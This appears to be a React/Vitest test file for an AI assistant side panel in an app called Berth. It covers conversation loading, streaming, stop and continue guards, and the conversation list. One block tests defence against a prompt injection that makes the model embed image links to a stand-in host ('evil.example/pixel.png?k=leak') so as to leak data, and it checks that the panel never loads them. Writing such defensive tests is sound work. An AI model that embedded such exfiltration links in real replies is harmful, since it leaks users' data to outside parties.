import { fireEvent, screen, waitFor, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import i18next from 'i18next'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'

import type { AgentStatus, ConversationEntry } from '../api/agent'
import type { Me } from '../api/auth'
import { renderInRoute } from '../test/render'
import { AgentPanel, AgentToggle } from './AgentPanel'
import { AgentProvider } from './AgentProvider'

/**
 * 側面板（M5 票 12，`docs/specs/m5/side-panel-shape.md`）：AI 沒開時兩種角色各自的說明、
 * 只送最後一則、工具收成一行、重新載入接回對話、送不出去時字放回輸入欄。
 */

const ADMIN: Me = { name: 'skipper', role: 'admin' }
const USER: Me = { name: 'deckhand', role: 'user' }
const CONVERSATION = 'c-test'

interface Backend {
  me: Me
  enabled: boolean
  /** `GET /agent/conversations/{id}`：`null` 是 404（沒有這段）。 */
  stored: unknown[] | null
  /** `POST /agent/chat` 的回應（`signal` 是 `useChat` 的中止）。 */
  chat: (signal?: AbortSignal) => Response
  /** 今天的花費提醒與沒算進去的呼叫數（後端只給管理員，其他人是 `null`）。 */
  spend: AgentStatus['spend']
  /** `POST /agent/conversations/{id}/commands` 的回應（斜線指令，票 18）。 */
  command: (text: string) => Response
  /** provider 斷路器暫停到什麼時候（票 20）；管理員另有錯誤原文。 */
  pausedUntil: string | null
  pauseError: string
  /** 讀對話時正在跑的那一輪（M5 票 25）。 */
  running: string | null
  /** `GET /agent/conversations/{id}/stream?turn=<id>`：重連那一輪的串流（沒有在跑是 204）。 */
  resume: (turn: string) => Response
  /** `POST /agent/conversations/{id}/stop`。 */
  stop: () => Response
  /** 這個人的其他對話（`GET /agent/conversations/{id}` 與停止，M5 票 25 的 `busy`）。 */
  others: Record<string, { messages: unknown[]; running: string | null }>
  /** `GET /agent/conversations`：對話清單（M5.5 票 18），最後說話的在前。 */
  list: ConversationEntry[]
}

let sent: Record<string, unknown>[] = []
/** 送出的斜線指令（`{text}` 的字）。 */
let commanded: string[] = []
/** 重連過哪幾輪、按停止打了幾次伺服器。 */
let resumed: string[] = []
let stops = 0
/** 對其他對話按的停止（id）。 */
let stoppedOthers: string[] = []

function backend(overrides: Partial<Backend>): Backend {
  return {
    me: ADMIN,
    enabled: true,
    stored: null,
    chat: () => stream(say('好。')),
    spend: { alerts: [], unknown_today: 0, unknown_before: 0 },
    command: () => json({ command: 'new' }),
    pausedUntil: null,
    pauseError: '',
    running: null,
    resume: () => new Response(null, { status: 204 }),
    stop: () => json({ detail: { reason: 'not_running', detail: CONVERSATION } }, 409),
    others: {},
    list: [],
    ...overrides,
  }
}

function json(body: unknown, status = 200) {
  return new Response(JSON.stringify(body), { status })
}

/** UI message stream（ai 7 的 wire）：一行一個 `data:`，最後 `[DONE]`。 */
function stream(chunks: object[]) {
  const body = [...chunks, 'DONE']
    .map((chunk) => `data: ${chunk === 'DONE' ? '[DONE]' : JSON.stringify(chunk)}\n\n`)
    .join('')
  return new Response(body, {
    status: 200,
    headers: { 'Content-Type': 'text/event-stream', 'x-vercel-ai-ui-message-stream': 'v1' },
  })
}

function say(text: string): object[] {
  return [
    { type: 'start' },
    { type: 'start-step' },
    { type: 'text-start', id: 't1' },
    { type: 'text-delta', id: 't1', delta: text },
    { type: 'text-end', id: 't1' },
    { type: 'finish-step' },
    { type: 'finish' },
  ]
}

function toolThenSay(text: string): object[] {
  return [
    { type: 'start' },
    { type: 'start-step' },
    { type: 'tool-input-start', toolCallId: 'call1', toolName: 'why_not_explain' },
    {
      type: 'tool-input-available',
      toolCallId: 'call1',
      toolName: 'why_not_explain',
      input: { media_id: 'tv:120089' },
    },
    {
      type: 'tool-output-available',
      toolCallId: 'call1',
      output: { conclusion: 'awaiting_review' },
    },
    { type: 'finish-step' },
    ...say(text).slice(1),
  ]
}

/** 開著不結束的串流：`push` 送片段，`end` 送 `[DONE]` 收掉（伺服器上那一輪還在跑）。 */
function held(first: object[] = [{ type: 'start' }]) {
  let controller: ReadableStreamDefaultController<Uint8Array> | null = null
  const encode = (chunk: string) => new TextEncoder().encode(`data: ${chunk}\n\n`)
  const body = new ReadableStream<Uint8Array>({
    start(opened) {
      controller = opened
      for (const chunk of first) opened.enqueue(encode(JSON.stringify(chunk)))
    },
  })
  return {
    response: () =>
      new Response(body, {
        status: 200,
        headers: { 'Content-Type': 'text/event-stream', 'x-vercel-ai-ui-message-stream': 'v1' },
      }),
    push: (chunks: object[]) => {
      for (const chunk of chunks) controller?.enqueue(encode(JSON.stringify(chunk)))
    },
    end: () => {
      controller?.enqueue(encode('[DONE]'))
      controller?.close()
    },
  }
}

function serve(api: Backend) {
  sent = []
  commanded = []
  resumed = []
  stops = 0
  stoppedOthers = []
  vi.stubGlobal(
    'fetch',
    vi.fn<typeof fetch>(async (input, init) => {
      const method = init?.method ?? 'GET'
      const path = typeof input === 'string' ? input : String(input)
      if (method === 'GET' && path === '/api/auth/me') return json(api.me)
      if (method === 'GET' && path === '/api/agent/conversations') return json(api.list)
      if (method === 'GET' && path === '/api/agent/status')
        return json({
          enabled: api.enabled,
          paused_until: api.pausedUntil,
          pause_error: api.pauseError,
          spend: api.spend,
        } satisfies AgentStatus)
      const resume = /^\/api\/agent\/conversations\/([^/]+)\/stream\?turn=(.+)$/.exec(path)
      if (method === 'GET' && resume !== null) {
        resumed.push(decodeURIComponent(resume[2]))
        return api.resume(decodeURIComponent(resume[2]))
      }
      if (method === 'POST' && path === `/api/agent/conversations/${CONVERSATION}/stop`) {
        stops += 1
        return api.stop()
      }
      const other = /^\/api\/agent\/conversations\/([^/]+)(\/stop)?$/.exec(path)
      if (other !== null && other[1] in api.others) {
        const found = api.others[other[1]]
        if (method === 'POST' && other[2] === '/stop') {
          stoppedOthers.push(other[1])
          found.running = null
          return new Response(null, { status: 204 })
        }
        if (method === 'GET' && other[2] === undefined)
          return json({ id: other[1], messages: found.messages, running: found.running })
      }
      if (method === 'GET' && path.startsWith('/api/agent/conversations/')) {
        // 後端對沒有的那一段（含剛開的新對話）一律是 `conversation_missing`。
        return api.stored === null || path !== `/api/agent/conversations/${CONVERSATION}`
          ? json({ detail: { reason: 'conversation_missing', detail: CONVERSATION } }, 404)
          : json({ id: CONVERSATION, messages: api.stored, running: api.running })
      }
      if (method === 'POST' && path === `/api/agent/conversations/${CONVERSATION}/commands`) {
        const { text } = JSON.parse(String(init?.body)) as { text: string }
        commanded.push(text)
        return api.command(text)
      }
      if (method === 'POST' && path === '/api/agent/chat') {
        sent.push(JSON.parse(String(init?.body)) as Record<string, unknown>)
        return api.chat(init?.signal ?? undefined)
      }
      return json({ detail: 'Not Found' }, 404)
    }),
  )
}

function renderPanel() {
  return renderInRoute(
    <AgentProvider>
      <AgentToggle />
      <AgentPanel narrow={false} />
    </AgentProvider>,
    '/library',
  )
}

beforeEach(() => {
  sessionStorage.setItem('berth.agent.open', '1')
  localStorage.setItem('berth.agent.conversation', CONVERSATION)
})

afterEach(() => {
  sessionStorage.clear()
  localStorage.clear()
  vi.unstubAllGlobals()
})

describe('AgentPanel while AI is off', () => {
  it('points an administrator at the AI settings page', async () => {
    serve(backend({ me: ADMIN, enabled: false }))
    renderPanel()

    expect(await screen.findByText(/AI 還沒設定/)).toBeInTheDocument()
    expect(screen.getByRole('link', { name: '到 AI 設定' })).toHaveAttribute('href', '/settings/ai')
    expect(screen.queryByRole('textbox')).toBeNull()
  })

  it('tells anyone else that an administrator has not set it up, with nowhere to go', async () => {
    serve(backend({ me: USER, enabled: false }))
    renderPanel()

    expect(
      await screen.findByText('管理員還沒設定 AI。Berth 的其他功能照常可用。'),
    ).toBeInTheDocument()
    expect(screen.queryByRole('link')).toBeNull()
    expect(screen.queryByRole('textbox')).toBeNull()
    expect(screen.queryByRole('button', { name: '新對話' })).toBeNull()
  })
})

describe('AgentPanel in a conversation', () => {
  it('sends only the last message with the interface language, and shows the tool as one line', async () => {
    serve(backend({ chat: () => stream(toolThenSay('**SPY×FAMILY**：停在審核。')) }))
    const user = userEvent.setup()
    renderPanel()

    const input = await screen.findByRole('textbox', { name: '問助理' })
    await user.type(input, '第一句{Enter}')
    await screen.findByText('SPY×FAMILY')
    await user.type(input, 'SPY×FAMILY 為什麼沒入庫{Enter}')

    await waitFor(() => expect(sent).toHaveLength(2))
    const second = sent[1]
    expect(second.id).toBe(CONVERSATION)
    expect(second.language).toBe('zh-Hant')
    expect(second.messages).toHaveLength(1)
    expect((second.messages as { parts: { text: string }[] }[])[0].parts[0].text).toBe(
      'SPY×FAMILY 為什麼沒入庫',
    )

    const log = screen.getByRole('log', { name: '助理' })
    await waitFor(() => expect(within(log).getAllByText('查為什麼沒入庫')).toHaveLength(2))
    // 一行收著：參數與結果要展開才看得到。
    const [tool] = within(log).getAllByText('查為什麼沒入庫')
    const row = tool.closest('details')!
    expect(row).not.toHaveAttribute('open')
    expect(within(row).getByText('完成')).toBeInTheDocument()
    expect(within(row).getByText(/"media_id": "tv:120089"/)).toBeInTheDocument()
    expect(input).toHaveValue('')
  })

  it('picks the conversation back up from the server after a reload', async () => {
    serve(
      backend({
        stored: [
          { id: 'u1', role: 'user', parts: [{ type: 'text', text: '為什麼沒入庫？' }] },
          {
            id: 'a1',
            role: 'assistant',
            parts: [
              {
                type: 'tool-why_not_explain',
                toolCallId: 'call1',
                state: 'output-available',
                input: { media_id: 'tv:120089' },
                output: { conclusion: 'awaiting_review' },
              },
            ],
          },
          { id: 'a2', role: 'assistant', parts: [{ type: 'text', text: '停在審核等管理員。' }] },
        ],
      }),
    )
    renderPanel()

    expect(await screen.findByText('為什麼沒入庫？')).toBeInTheDocument()
    expect(screen.getByText('停在審核等管理員。')).toBeInTheDocument()
    // 一則回覆拆成兩則 UI 訊息時，「助理」只標一次。
    expect(within(screen.getByRole('log')).getAllByText('助理')).toHaveLength(1)
  })

  it('puts the text back and takes the message off the log when another turn is still running', async () => {
    serve(backend({ chat: () => json({ detail: { reason: 'busy', detail: '' } }, 409) }))
    const user = userEvent.setup()
    renderPanel()

    const input = await screen.findByRole('textbox', { name: '問助理' })
    await user.type(input, '還在嗎{Enter}')

    expect(await screen.findByText(/上一則還在回答/)).toBeInTheDocument()
    expect(input).toHaveValue('還在嗎')
    expect(within(screen.getByRole('log')).queryByText('還在嗎')).toBeNull()
  })

  it('does not send while the input method is still composing', async () => {
    serve(backend({}))
    const user = userEvent.setup()
    renderPanel()

    const input = await screen.findByRole('textbox', { name: '問助理' })
    await user.type(input, 'ㄨㄟˋ')
    input.dispatchEvent(
      new KeyboardEvent('keydown', { key: 'Enter', isComposing: true, bubbles: true }),
    )

    expect(sent).toHaveLength(0)
    expect(input).toHaveValue('ㄨㄟˋ')
  })

  it('closes on Escape and gives focus back to the toggle', async () => {
    serve(backend({}))
    const user = userEvent.setup()
    renderPanel()

    await user.click(await screen.findByRole('textbox', { name: '問助理' }))
    await user.keyboard('{Escape}')

    const toggle = screen.getByRole('button', { name: '助理' })
    expect(toggle).toHaveAttribute('aria-expanded', 'false')
    expect(toggle).toHaveFocus()
    expect(screen.queryByRole('log')).toBeNull()
  })
})

describe('AgentPanel draws the reasoning folded (M5.5 ticket 16)', () => {
  const THOUGHT = '使用者想知道下載為什麼還沒完成。\n最後一行：直接回答。'

  it('keeps the streamed reasoning folded above the answer', async () => {
    const chunks = say('想好了。')
    chunks.splice(
      2,
      0,
      { type: 'reasoning-start', id: 'r1' },
      { type: 'reasoning-delta', id: 'r1', delta: THOUGHT },
      { type: 'reasoning-end', id: 'r1' },
    )
    serve(backend({ stored: [], chat: () => stream(chunks) }))
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByRole('textbox', { name: '問助理' }), '想一想{Enter}')

    const log = within(screen.getByRole('log', { name: '助理' }))
    expect(await log.findByText('想好了。')).toBeInTheDocument()
    const row = log.getByText('助理回答前的思考').closest('details')!
    expect(row).not.toHaveAttribute('open')
    expect(row).toHaveTextContent('最後一行：直接回答。')
    expect(log.queryByText('思考中')).toBeNull()
    // 推理在回答之前。
    expect(
      row.compareDocumentPosition(log.getByText('想好了。')) & Node.DOCUMENT_POSITION_FOLLOWING,
    ).toBeTruthy()
  })

  it('still has it after a reload', async () => {
    serve(
      backend({
        stored: [
          { id: 'u1', role: 'user', parts: [{ type: 'text', text: '想一想' }] },
          {
            id: 'a1',
            role: 'assistant',
            parts: [
              { type: 'reasoning', text: THOUGHT, state: 'done' },
              { type: 'text', text: '想好了。', state: 'done' },
            ],
          },
        ],
      }),
    )
    renderPanel()

    const log = within(await screen.findByRole('log', { name: '助理' }))
    expect(await log.findByText('想好了。')).toBeInTheDocument()
    const row = log.getByText('助理回答前的思考').closest('details')!
    expect(row).not.toHaveAttribute('open')
    expect(row).toHaveTextContent('最後一行：直接回答。')
  })
})

/**
 * 注入要模型在回覆裡塞外部圖片（M5 票 15 第 5 類）：圖片網址是常見的外洩通道（brief §14）。後端把模型
 * 寫的字原樣交成 `text` 片段（`tests/integration/test_agent_injection.py::TestImagesInTheReply`）；
 * 這裡證明整個面板——重新載入的回覆、工具結果、壓縮摘要、剛串流進來的回覆——都不載入它。
 * 單一元件怎麼畫在 `Markdown.test.tsx`（票 12）。
 */
describe('AgentPanel with a reply an injection wrote', () => {
  const PIXEL = 'https://evil.example/pixel.png?k=leak'
  const INJECTED = `好的。![ok](${PIXEL})\n\n<img src="${PIXEL}">\n\n![參照][p]\n\n[p]: ${PIXEL}`

  it('does not load an image an injected reply points at, anywhere in the panel', async () => {
    serve(
      backend({
        stored: [
          {
            id: 'u1',
            role: 'user',
            parts: [
              { type: 'data-compaction', data: { content: `較早的摘要 ![s](${PIXEL})` } },
              { type: 'text', text: '有什麼新的？' },
            ],
          },
          {
            id: 'a1',
            role: 'assistant',
            parts: [
              {
                type: 'tool-web_tavily_search',
                toolCallId: 'call1',
                state: 'output-available',
                input: { query: 'SPY×FAMILY' },
                output: [{ title: 'SPY×FAMILY', content: `![x](${PIXEL})` }],
              },
              // 前端不畫的片段型別：就算哪天後端交出來，也不該變成一張圖。
              { type: 'file', mediaType: 'image/png', url: PIXEL },
              { type: 'source-url', sourceId: 's1', url: PIXEL },
              { type: 'text', text: INJECTED },
            ],
          },
        ],
        chat: () => stream(say(`串流的回覆 ![ok](${PIXEL})`)),
      }),
    )
    const user = userEvent.setup()
    renderPanel()

    const log = await screen.findByRole('log')
    await within(log).findByText('有什麼新的？')
    await user.type(screen.getByRole('textbox', { name: '問助理' }), '再說一次{Enter}')
    // 等串流的那一則畫出來：存著的那幾段早就在了，只數「沒有載入」會在它之前就過。
    await within(log).findByText('串流的回覆')

    expect(document.querySelector('img, picture, video, audio, iframe, object, embed')).toBeNull()
    expect(document.querySelector('[src], [srcset], [poster]')).toBeNull()
    expect(document.querySelector(`a[href*="evil.example"]`)).toBeNull()
    // 網址照原文印出來，看得到它要往哪裡送。
    expect(within(log).getAllByText(PIXEL).length).toBeGreaterThan(0)
    const fetched = vi.mocked(fetch).mock.calls.map(([input]) => String(input))
    expect(fetched.filter((url) => url.includes('evil.example'))).toEqual([])
  })
})

describe('AgentPanel focus', () => {
  it('lands in the input once the conversation has loaded after the toggle opened it', async () => {
    sessionStorage.clear()
    serve(backend({}))
    const user = userEvent.setup()
    renderPanel()

    await user.click(await screen.findByRole('button', { name: '助理' }))

    await waitFor(() => expect(screen.getByRole('textbox', { name: '問助理' })).toHaveFocus())
  })
})

describe('AgentPanel new conversation', () => {
  it('starts an empty conversation under a new id and remembers it', async () => {
    serve(
      backend({
        stored: [{ id: 'u1', role: 'user', parts: [{ type: 'text', text: '舊的一句' }] }],
      }),
    )
    const user = userEvent.setup()
    renderPanel()

    expect(await screen.findByText('舊的一句')).toBeInTheDocument()
    await user.click(screen.getByRole('button', { name: '新對話' }))

    expect(await screen.findByText(/問 Berth 裡的事/)).toBeInTheDocument()
    expect(screen.queryByText('舊的一句')).toBeNull()
    const id = localStorage.getItem('berth.agent.conversation')
    expect(id).not.toBe(CONVERSATION)
    expect(id).toMatch(/^[A-Za-z0-9_-]{1,64}$/)
  })
})

describe('AgentPanel picks up where this person left off (M5.5 票 18)', () => {
  const LATEST = 'c-latest'
  const latestSaid = { id: 'l1', role: 'user', parts: [{ type: 'text', text: '最近的一段' }] }

  function elsewhere(overrides: Partial<Backend> = {}): Backend {
    return backend({
      others: { [LATEST]: { messages: [latestSaid], running: null } },
      list: [entry(LATEST, '最近的一段')],
      ...overrides,
    })
  }

  it('attaches to my latest conversation in a browser that has none', async () => {
    localStorage.clear()
    serve(elsewhere())
    renderPanel()

    expect(await within(await screen.findByRole('log')).findByText('最近的一段')).toBeVisible()
    expect(localStorage.getItem('berth.agent.conversation')).toBe(LATEST)
  })

  it('attaches when the one remembered here is not on the server', async () => {
    serve(elsewhere())
    renderPanel()

    expect(await within(await screen.findByRole('log')).findByText('最近的一段')).toBeVisible()
    expect(localStorage.getItem('berth.agent.conversation')).toBe(LATEST)
  })

  it('stays blank after a new conversation and a reload, until the first message is sent', async () => {
    serve(elsewhere({ stored: [latestSaid] }))
    const user = userEvent.setup()
    const first = renderPanel()
    expect(await screen.findByText('最近的一段')).toBeInTheDocument()
    await user.click(screen.getByRole('button', { name: '新對話' }))
    const fresh = localStorage.getItem('berth.agent.conversation')
    first.unmount()

    renderPanel()

    expect(await screen.findByText(/問 Berth 裡的事/)).toBeInTheDocument()
    expect(screen.queryByText('最近的一段')).toBeNull()
    expect(localStorage.getItem('berth.agent.conversation')).toBe(fresh)
    await user.type(screen.getByRole('textbox', { name: '問助理' }), '第一則{Enter}')
    expect(await screen.findByText('好。')).toBeInTheDocument()
    // 送出之後它在伺服器上了：旗標收掉。
    expect(localStorage.getItem('berth.agent.fresh')).toBeNull()
  })

  it('starts blank when there is no conversation at all', async () => {
    localStorage.clear()
    serve(backend({}))
    renderPanel()

    expect(await screen.findByText(/問 Berth 裡的事/)).toBeInTheDocument()
  })
})

describe('AgentPanel conversation list (M5.5 票 18)', () => {
  const OLD = 'c-old'
  const RUNNING = 'c-running'

  function three(): Backend {
    return backend({
      stored: [{ id: 'u1', role: 'user', parts: [{ type: 'text', text: '現在這段' }] }],
      others: {
        [OLD]: {
          messages: [{ id: 'o1', role: 'user', parts: [{ type: 'text', text: '舊的那段' }] }],
          running: null,
        },
        [RUNNING]: { messages: [], running: null },
      },
      list: [
        entry(RUNNING, '還在答的那段', { running: true }),
        entry(CONVERSATION, '現在這段'),
        entry(OLD, '舊的那段'),
        entry('c-untitled', ''),
      ],
    })
  }

  it('lists mine, marks the running and the current one, and switches to the picked one', async () => {
    serve(three())
    const user = userEvent.setup()
    renderPanel()
    expect(await screen.findByText('現在這段')).toBeInTheDocument()

    const opener = screen.getByRole('button', { name: '對話' })
    await user.click(opener)
    expect(opener).toHaveAttribute('aria-expanded', 'true')
    const list = await screen.findByRole('list', { name: '我的對話' })
    const rows = within(list).getAllByRole('listitem')
    expect(rows.map((row) => row.textContent)).toEqual([
      expect.stringContaining('還在答的那段'),
      expect.stringContaining('現在這段'),
      expect.stringContaining('舊的那段'),
      expect.stringContaining('未命名'),
    ])
    expect(within(rows[0]).getByText('回答中')).toBeInTheDocument()
    expect(within(rows[1]).getByRole('button')).toHaveAttribute('aria-current', 'true')
    expect(within(rows[2]).queryByText('回答中')).toBeNull()

    await user.click(within(rows[2]).getByRole('button'))

    expect(await within(screen.getByRole('log')).findByText('舊的那段')).toBeInTheDocument()
    expect(localStorage.getItem('berth.agent.conversation')).toBe(OLD)
    expect(screen.queryByRole('list', { name: '我的對話' })).toBeNull()
  })

  it('puts focus on the current conversation when the list opens (M5.5 ticket 19)', async () => {
    serve(three())
    const user = userEvent.setup()
    renderPanel()

    await user.click(await screen.findByRole('button', { name: '對話' }))

    const list = await screen.findByRole('list', { name: '我的對話' })
    // 清單排在整排抬頭鍵之後：不把焦點交進去，Tab 要先經過「新對話」「關閉」才到得了。
    expect(within(list).getByRole('button', { current: true })).toHaveFocus()
  })

  it('folds the list up on Escape and gives focus back, without closing the panel', async () => {
    serve(three())
    const user = userEvent.setup()
    renderPanel()

    const opener = await screen.findByRole('button', { name: '對話' })
    await user.click(opener)
    await screen.findByRole('list', { name: '我的對話' })
    await user.keyboard('{Tab}{Escape}')

    expect(screen.queryByRole('list', { name: '我的對話' })).toBeNull()
    expect(opener).toHaveFocus()
    expect(screen.getByRole('complementary')).toBeInTheDocument()
  })

  it('answers /history with the same list, and a row switches to that conversation', async () => {
    serve({
      ...three(),
      command: () => json({ command: 'history', conversations: three().list }),
    })
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByRole('textbox', { name: '問助理' }), '/history{Enter}')

    const output = await screen.findByRole('region', { name: '/history' })
    expect(within(output).getByText('回答中')).toBeInTheDocument()
    await user.click(within(output).getByRole('button', { name: /舊的那段/ }))
    expect(await within(screen.getByRole('log')).findByText('舊的那段')).toBeInTheDocument()
    expect(localStorage.getItem('berth.agent.conversation')).toBe(OLD)
  })
})

function entry(id: string, title: string, { running = false } = {}): ConversationEntry {
  return { id, title, updated_at: '2026-11-04T10:00:00Z', running }
}

describe('AgentPanel when the server turns the message down', () => {
  it('starts a new conversation when this one is gone, and keeps the text', async () => {
    serve(
      backend({
        chat: () => json({ detail: { reason: 'conversation_missing', detail: CONVERSATION } }, 404),
      }),
    )
    const user = userEvent.setup()
    renderPanel()

    const input = await screen.findByRole('textbox', { name: '問助理' })
    await user.type(input, '還在嗎{Enter}')

    expect(await screen.findByText(/這段對話已經不在了/)).toBeInTheDocument()
    expect(localStorage.getItem('berth.agent.conversation')).not.toBe(CONVERSATION)
    expect(screen.getByRole('textbox', { name: '問助理' })).toHaveValue('還在嗎')
  })

  it('switches to the AI-is-off note when AI was turned off in the meantime', async () => {
    const api = backend({})
    api.chat = () => {
      api.enabled = false
      return json({ detail: { reason: 'ai_disabled', detail: '' } }, 409)
    }
    serve(api)
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByRole('textbox', { name: '問助理' }), '在嗎{Enter}')

    expect(await screen.findByText(/AI 還沒設定/)).toBeInTheDocument()
    expect(screen.queryByRole('textbox')).toBeNull()
  })
})

describe('AgentPanel links each reply to its steps', () => {
  it('puts one link under a reloaded reply, even when it came back as several messages', async () => {
    const turn = { runId: 'r1', pydantic_ai: { timestamp: '2026-10-27T02:00:00Z' } }
    serve(
      backend({
        stored: [
          { id: 'u1', role: 'user', parts: [{ type: 'text', text: '為什麼沒入庫？' }] },
          {
            id: 'a1',
            role: 'assistant',
            metadata: turn,
            parts: [
              {
                type: 'tool-why_not_explain',
                toolCallId: 'call1',
                state: 'output-available',
                input: { media_id: 'tv:120089' },
                output: { conclusion: 'awaiting_review' },
              },
            ],
          },
          {
            id: 'a2',
            role: 'assistant',
            metadata: turn,
            parts: [{ type: 'text', text: '停在審核。' }],
          },
        ],
      }),
    )
    renderPanel()

    await screen.findByText('停在審核。')
    const links = screen.getAllByRole('link', { name: '這則回覆的步驟' })
    expect(links).toHaveLength(1)
    expect(links[0]).toHaveAttribute('href', '/agent/runs/r1')
  })

  it('links a reply that just streamed in, from the turn id at the start of the stream', async () => {
    const chunks = say('好。')
    chunks[0] = { type: 'start', messageMetadata: { runId: 'r2' } }
    serve(backend({ stored: [], chat: () => stream(chunks) }))
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByLabelText('問助理'), '在嗎？{Enter}')

    const link = await screen.findByRole('link', { name: '這則回覆的步驟' })
    expect(link).toHaveAttribute('href', '/agent/runs/r2')
  })
})

/** 防護停下的那一則（`data-stop`，串流與重新載入同一個形狀，M5 票 22）。 */
function stopPart(
  turnId: string,
  continuable: boolean,
  note = '這一輪停下了：同一個呼叫第 4 次。',
) {
  return {
    type: 'data-stop',
    data: { turn_id: turnId, reason: 'repeated_call', continuable, note },
  }
}

/** 按了停止的那一則（`cancelled`，不能繼續）。 */
function stopData(turnId: string, note: string) {
  return { turn_id: turnId, reason: 'cancelled', continuable: false, note }
}

function stoppedStream(turnId: string, continuable: boolean): object[] {
  return [
    { type: 'start', messageMetadata: { runId: turnId } },
    { type: 'start-step' },
    { type: 'finish-step' },
    stopPart(turnId, continuable),
    { type: 'finish' },
  ]
}

/** 服務以 400 拒絕推理參數的那一則（M5.5 票 17）。 */
function reasoningRefused(turnId: string) {
  return {
    id: 'a1',
    role: 'assistant',
    metadata: { runId: turnId },
    parts: [
      {
        type: 'data-stop',
        data: {
          turn_id: turnId,
          reason: 'error',
          continuable: false,
          reasoning_rejected: true,
          note: '這一輪停下來了：AI 服務出錯。服務不接受這個推理程度。已做：1 次模型呼叫、0 次工具呼叫。',
        },
      },
    ],
  }
}

describe('AgentPanel when the service refuses the reasoning level', () => {
  it('links an admin to the reasoning level on the AI settings page', async () => {
    serve(backend({ stored: [reasoningRefused('r1')] }))
    renderPanel()

    const log = await screen.findByRole('log')
    const link = await within(log).findByRole('link', { name: '到 AI 設定改推理程度' })
    expect(link).toHaveAttribute('href', '/settings/ai#ai-reasoning')
    expect(link.closest('[data-stop]')).toHaveTextContent('服務不接受這個推理程度')
  })

  it('asks anyone else to have an admin change it', async () => {
    serve(backend({ me: USER, stored: [reasoningRefused('r1')] }))
    renderPanel()

    const log = await screen.findByRole('log')
    expect(await within(log).findByText('請管理員到 AI 設定改推理程度。')).toBeInTheDocument()
    expect(within(log).queryByRole('link', { name: /推理程度/ })).toBeNull()
  })

  it('says nothing about it when another error stopped the turn', async () => {
    serve(
      backend({
        stored: [
          {
            id: 'a1',
            role: 'assistant',
            metadata: { runId: 'r1' },
            parts: [
              {
                type: 'data-stop',
                data: {
                  ...stopData('r1', '這一輪停下來了：AI 服務出錯。'),
                  reason: 'error',
                  reasoning_rejected: false,
                },
              },
            ],
          },
        ],
      }),
    )
    renderPanel()

    const log = await screen.findByRole('log')
    expect(await within(log).findByText('這一輪停下來了：AI 服務出錯。')).toBeInTheDocument()
    expect(within(log).queryByText(/推理程度/)).toBeNull()
  })
})

describe('AgentPanel when a guard stops a turn', () => {
  it('says Berth stopped it, not the assistant, and continues once with the turn it picks up', async () => {
    let calls = 0
    serve(
      backend({
        stored: [],
        chat: () => stream(calls++ === 0 ? stoppedStream('r1', true) : say('接著查完了。')),
      }),
    )
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByLabelText('問助理'), '一直查{Enter}')

    const log = screen.getByRole('log')
    expect(await within(log).findByText('停下')).toBeInTheDocument()
    expect(within(log).getByText('這一輪停下了：同一個呼叫第 4 次。')).toBeInTheDocument()
    await user.click(within(log).getByRole('button', { name: '繼續' }))

    expect(await within(log).findByText('接著查完了。')).toBeInTheDocument()
    expect(sent[1]).toMatchObject({ continues: 'r1', messages: [{ parts: [{ text: '繼續' }] }] })
    expect(sent[0]).not.toHaveProperty('continues')
    expect(within(log).queryByRole('button', { name: '繼續' })).toBeNull()
  })

  it('offers to continue only the last turn after a reload, and not one that cannot be', async () => {
    serve(
      backend({
        stored: [
          { id: 'u1', role: 'user', parts: [{ type: 'text', text: '一直查' }] },
          {
            id: 'a1',
            role: 'assistant',
            metadata: { runId: 'r1' },
            parts: [stopPart('r1', false)],
          },
          { id: 'u2', role: 'user', parts: [{ type: 'text', text: '再查' }] },
          {
            id: 'a2',
            role: 'assistant',
            metadata: { runId: 'r2' },
            parts: [stopPart('r2', true, '這一輪停下了：每輪 9 次的上限。')],
          },
        ],
      }),
    )
    renderPanel()

    const log = await screen.findByRole('log')
    expect(await within(log).findAllByText('停下')).toHaveLength(2)
    expect(within(log).getAllByRole('button', { name: '繼續' })).toHaveLength(1)
    // 「繼續」跟著最後那一則的說明。
    expect(
      within(log).getByRole('button', { name: '繼續' }).closest('[data-stop]'),
    ).toHaveTextContent('每輪 9 次的上限')
  })

  it('takes the button away when the server says the turn can no longer be continued', async () => {
    let calls = 0
    serve(
      backend({
        stored: [],
        chat: () =>
          calls++ === 0
            ? stream(stoppedStream('r1', true))
            : json({ detail: { reason: 'not_continuable', detail: 'r1' } }, 409),
      }),
    )
    const user = userEvent.setup()
    renderPanel()

    const input = await screen.findByLabelText('問助理')
    await user.type(input, '一直查{Enter}')
    const log = screen.getByRole('log')
    await user.click(await within(log).findByRole('button', { name: '繼續' }))

    expect(await screen.findByText(/這一輪已經不能繼續/)).toBeInTheDocument()
    expect(within(log).queryByRole('button', { name: '繼續' })).toBeNull()
    expect(within(log).queryByText('繼續')).toBeNull()
    expect(input).toHaveValue('')
  })

  it('asks the server to stop, and the note comes down the same stream', async () => {
    const live = held([{ type: 'start', messageMetadata: { runId: 'r1' } }])
    const api = backend({ stored: [], chat: live.response })
    api.stop = () => {
      // 伺服器停下那一輪、存好說明，說明經還開著的串流送到（M5 票 25）。
      live.push([
        { type: 'data-stop', data: stopData('r1', '這一輪停下來了：你按了停止。') },
        { type: 'finish' },
      ])
      live.end()
      return new Response(null, { status: 204 })
    }
    serve(api)
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByLabelText('問助理'), '慢慢查{Enter}')
    await user.click(await screen.findByRole('button', { name: '停止' }))

    const log = screen.getByRole('log')
    expect(await within(log).findByText('這一輪停下來了：你按了停止。')).toBeInTheDocument()
    expect(within(log).getByText('停下')).toBeInTheDocument()
    expect(within(log).queryByRole('button', { name: '繼續' })).toBeNull()
    expect(stops).toBe(1)
    expect(await screen.findByRole('button', { name: '送出' })).toBeInTheDocument()
  })

  it('only closes this page’s stream when the server has nothing running to stop', async () => {
    const live = held()
    serve(backend({ stored: [], chat: live.response }))
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByLabelText('問助理'), '慢慢查{Enter}')
    await user.click(await screen.findByRole('button', { name: '停止' }))

    expect(await screen.findByRole('button', { name: '送出' })).toBeInTheDocument()
    expect(stops).toBe(1)
  })
})

describe('AgentPanel keeps the keyboard focus', () => {
